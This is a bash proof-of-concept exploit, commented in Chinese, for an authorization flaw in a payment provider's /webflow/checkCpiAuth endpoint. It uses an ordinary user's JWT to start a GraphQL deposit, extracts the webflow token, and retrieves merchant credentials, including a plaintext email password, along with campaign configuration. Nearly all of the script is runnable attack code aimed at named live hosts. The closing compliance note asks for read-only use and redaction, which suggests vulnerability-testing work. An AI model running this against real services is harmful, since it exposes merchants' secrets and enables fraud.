#!/usr/bin/env bash
# Express Connect / Gigadat PSP —— /webflow/checkCpiAuth 越权读取商户凭据与 campaign 配置
# 用法: SITE=https://<白标站> JWT='<普通用户 Bearer>' CURRENCY=CAD AMOUNT=30 bash webflow_checkcpiauth.sh
# 前置: 任意普通账号的 Bearer JWT（登录 /graphql 会话 token）；本机有代理时加 --noproxy '*'。
# 说明: SubmitFiatDeposit 的 mutation 文本各站不同，先从站点 JS bundle 抄（grep SubmitFiatDeposit），
#      再填进下面的 GQL_MUTATION；本脚本只固定变量与流程，不伪造字段。

set -u
SITE="${SITE:-https://<white-label-site>}"
JWT="${JWT:-<ordinary-user-jwt>}"
PSP="${PSP:-https://interac.express-connect.com}"
CURRENCY="${CURRENCY:-CAD}"
AMOUNT="${AMOUNT:-30}"
UA="${ARTEX_UA:-Mozilla/5.0}"

# ---- 0) 先确认栈与 PSP ----------------------------------------------------
# curl -s "$SITE" | grep -oE 'src="[^"]+\.js"'          # 找 bundle
# 在 bundle 里 grep: SubmitFiatDeposit / PAY88 / INTERAC / express-connect

# ---- 1) 普通用户下单，自取 webflow JWT + transaction uuid ------------------
# 变量定义见 GraphQL 变量；mutation 文本从 bundle 抄，保持原样
read -r -d '' GQL_MUTATION <<'EOF'
mutation SubmitFiatDeposit($input: SubmitFiatDepositInput!) {
  banking { submitFiatDeposit(input: $input) { result { success url } } }
}
EOF

read -r -d '' GQL_VARS <<EOF
{
  "input": {
    "method": "PAY88",
    "provider": "INTERAC",
    "providerMethod": "BANK_TRANSFER",
    "currency": "${CURRENCY}",
    "amount": ${AMOUNT},
    "requisites": {
      "CUSTOMER_FULL_NAME": "<持卡人姓名>",
      "PHONE": "<10位本地手机号>"
    }
  }
}
EOF

BODY=$(python3 - "$GQL_MUTATION" "$GQL_VARS" <<'PY'
import json,sys
print(json.dumps({"query":sys.argv[1],"variables":json.loads(sys.argv[2])}))
PY
)

RESP=$(curl -sS -k --noproxy '*' --max-time 30 \
  -H "Authorization: Bearer ${JWT}" \
  -H 'Content-Type: application/json' \
  -H "User-Agent: ${UA}" \
  --data-binary "$BODY" \
  "${SITE%/}/graphql")
echo "[submit] $RESP"
echo "$RESP" > submit_fiat_deposit.json

URL=$(printf '%s' "$RESP" | python3 -c 'import json,sys;d=json.load(sys.stdin);print(d["data"]["banking"]["submitFiatDeposit"]["result"].get("url") or "")')
[ -z "$URL" ] && { echo "!! 没拿到 webflow url：看 result.success / 报错，确认币种与 PSP 匹配"; exit 1; }

TOKEN=$(printf '%s' "$URL" | sed -n 's/.*[?&]token=\([^&]*\).*/\1/p')
TX=$(printf '%s' "$URL"  | sed -n 's/.*[?&]transaction=\([^&]*\).*/\1/p')
echo "[webflow] tx=$TX token_len=${#TOKEN}"
printf '%s' "$TOKEN" > webflow_token.txt; printf '%s' "$TX" > tx_ref.txt

# ---- 2) 越权读取 checkCpiAuth ---------------------------------------------
curl -sS -k --noproxy '*' --max-time 30 \
  -H "User-Agent: ${UA}" \
  -o checkcpiauth.json \
  -w '[checkCpiAuth] HTTP %{http_code} len=%{size_download}\n' \
  "${PSP%/}/webflow/checkCpiAuth?transaction=${TX}&token=${TOKEN}"

python3 - <<'PY'
import json
try:
    d=json.load(open('checkcpiauth.json'))
except Exception as e:
    print("!! 非 JSON（HTML/空体/错误页）→ 未拿到:",e); raise SystemExit

def dig(o,key):
    if isinstance(o,dict):
        if key in o: return o[key]
        for v in o.values():
            r=dig(v,key)
            if r is not None: return r
    elif isinstance(o,list):
        for v in o:
            r=dig(v,key)
            if r is not None: return r
    return None

print("[etiEmail]", dig(d,'etiEmail'))
print("[etiPassword KEYS]", list(dig(d,'etiPassword').keys()) if isinstance(dig(d,'etiPassword'),dict) else dig(d,'etiPassword'))
print("[campaign]", {k:dig(d,'campaign').get(k) for k in ('listener','merchantGroupId','successUri','isListenerEditable')} if isinstance(dig(d,'campaign'),dict) else None)
print("[CPILimits]", dig(d,'CPILimits') is not None)
print("[financialInstitutions]", len(dig(d,'financialInstitutions') or []))
PY

# ---- 3) 阴性对照：无 token / 假 token 必须 400 ----------------------------
curl -sS -k --noproxy '*' --max-time 20 -o neg_notoken.out -w '[neg no-token] HTTP %{http_code} len=%{size_download}\n' \
  "${PSP%/}/webflow/checkCpiAuth?transaction=${TX}"
curl -sS -k --noproxy '*' --max-time 20 -o neg_badtoken.out -w '[neg bad-token] HTTP %{http_code} len=%{size_download}\n' \
  "${PSP%/}/webflow/checkCpiAuth?transaction=${TX}&token=abc.def.ghi"

# ============================ 判据 ============================
# 成立: checkCpiAuth 200 + ~200KB JSON，含 etiEmail.email、etiPassword.password（明文）、
#       campaign{listener,merchantGroupId,...}、CPILimits、financialInstitutions[]；
#       同时 无token/假token 均为 400 1421B "<title>Invalid Request</title>"。
# 不成立: 200 但 HTML/空数组/code:-1；或 400/401（token 过期或本站不接该 PSP）。
# 失败常见原因:
#   * mutation 文本/字段名抄错 → GraphQL 返回 errors，拿不到 url
#   * 币种用错（该 PSP 走 CAD/INTERAC）→ success=false
#   * webflow JWT 短效，过期后重下单
#   * 走了本地代理 → --noproxy '*'
#   * PSP 主机猜错 → 用站点 bundle 里实际出现的域名
#
# 边界与合规: 本条只读。etiPassword 是商户用于自动核销入金的邮箱口令，
#   不要拿它登录第三方邮箱（第三方基础设施，超授权）；入库/报告一律脱敏。
